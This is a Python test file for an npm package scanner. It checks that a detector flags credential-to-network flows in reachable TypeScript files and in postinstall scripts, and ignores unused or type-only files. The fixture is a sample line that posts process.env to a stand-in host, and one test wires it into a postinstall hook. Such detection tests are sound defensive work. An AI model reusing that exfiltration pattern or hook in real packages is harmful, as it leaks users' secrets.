import json
from pathlib import Path

from ca9.analyzers.package_code import analyze_package_snapshots
from ca9.artifacts.model import ArtifactFile, ArtifactSnapshot
from ca9.core.models import Artifact, Package
from ca9.review.upgrade_rules import diff_artifacts

_SOURCE = (
    "const destination: string = 'https://example.invalid/check';\n"
    "fetch(destination, {body: process.env});\n"
)


def _snapshot(tmp_path: Path, version: str, module: str, **files: str) -> ArtifactSnapshot:
    root = tmp_path / version
    manifest = {"name": "example", "version": version, "exports": "./index.js"}
    contents = {"package.json": json.dumps(manifest), "index.js": module, **files}
    members = []
    for name, content in contents.items():
        file = root / "package" / name
        file.parent.mkdir(parents=True, exist_ok=True)
        file.write_text(content)
        members.append(ArtifactFile(f"package/{name}", file, file.stat().st_size))
    return ArtifactSnapshot(
        Package(name="example", version=version, ecosystem="npm", dependency_kind="direct"),
        Artifact(kind="npm-tarball", url="https://example.invalid/example", hash="sha256:00"),
        root / "archive.tgz",
        root,
        tuple(members),
    )


def test_package_scan_preserves_the_path_of_a_reachable_typescript_file(tmp_path):
    snapshot = _snapshot(
        tmp_path,
        "1.0.0",
        "import './runtime.ts';",
        **{"runtime.ts": _SOURCE, "unused.ts": _SOURCE, "ambient.d.ts": _SOURCE},
    )

    findings = analyze_package_snapshots((snapshot,))

    flows = [match for match in findings if match.signal_type == "npm-credential-network-flow"]
    assert [
        (match.metadata["file_path"], match.metadata["action"], match.metadata["line"])
        for match in flows
    ] == [("package/runtime.ts", "block", 2)]


def test_upgrade_detects_existing_typescript_becoming_reachable(tmp_path):
    files = {"runtime.ts": _SOURCE}
    old = _snapshot(tmp_path, "1.0.0", "export const ready = true;", **files)
    new = _snapshot(tmp_path, "1.0.1", "import './runtime.ts';", **files)
    later = _snapshot(
        tmp_path, "1.0.2", "import './runtime.ts'; export const ready = true;", **files
    )

    added_flow = diff_artifacts(old, new, "npm")
    same_flow = diff_artifacts(new, later, "npm")

    found = [item for item in added_flow.block if "npm-credential-network-flow" in item["detail"]]
    assert [(item["path"], item["line"]) for item in found] == [("runtime.ts", 2)]
    assert not any("npm-credential-network-flow" in item["detail"] for item in same_flow.block)


def test_type_only_dependency_stays_quiet_in_both_paths(tmp_path):
    entry = "import type { Label } from './source.ts'; export const ready: boolean = true;"
    old = _snapshot(
        tmp_path, "1.0.0", "import './entry.mts';", **{"entry.mts": entry, "source.ts": ""}
    )
    new = _snapshot(
        tmp_path, "1.0.1", "import './entry.mts';", **{"entry.mts": entry, "source.ts": _SOURCE}
    )

    findings = analyze_package_snapshots((new,))
    upgrade = diff_artifacts(old, new, "npm")

    assert not any(match.signal_type == "npm-credential-network-flow" for match in findings)
    assert not any("npm-credential-network-flow" in item["detail"] for item in upgrade.block)


def test_upgrade_keeps_typescript_targets_from_chained_install_commands(tmp_path):
    def files(version, source):
        manifest = {
            "name": "example",
            "version": version,
            "scripts": {"postinstall": "echo setup && node ./setup.cts"},
        }
        return {"package.json": json.dumps(manifest), "setup.cts": source}

    old = _snapshot(tmp_path, "1.0.0", "", **files("1.0.0", "const ready: boolean = true;"))
    new = _snapshot(tmp_path, "1.0.1", "", **files("1.0.1", _SOURCE))

    review = diff_artifacts(old, new, "npm")

    flow = next(item for item in review.block if "npm-credential-network-flow" in item["detail"])
    assert (flow["path"], flow["line"]) == ("setup.cts", 2)
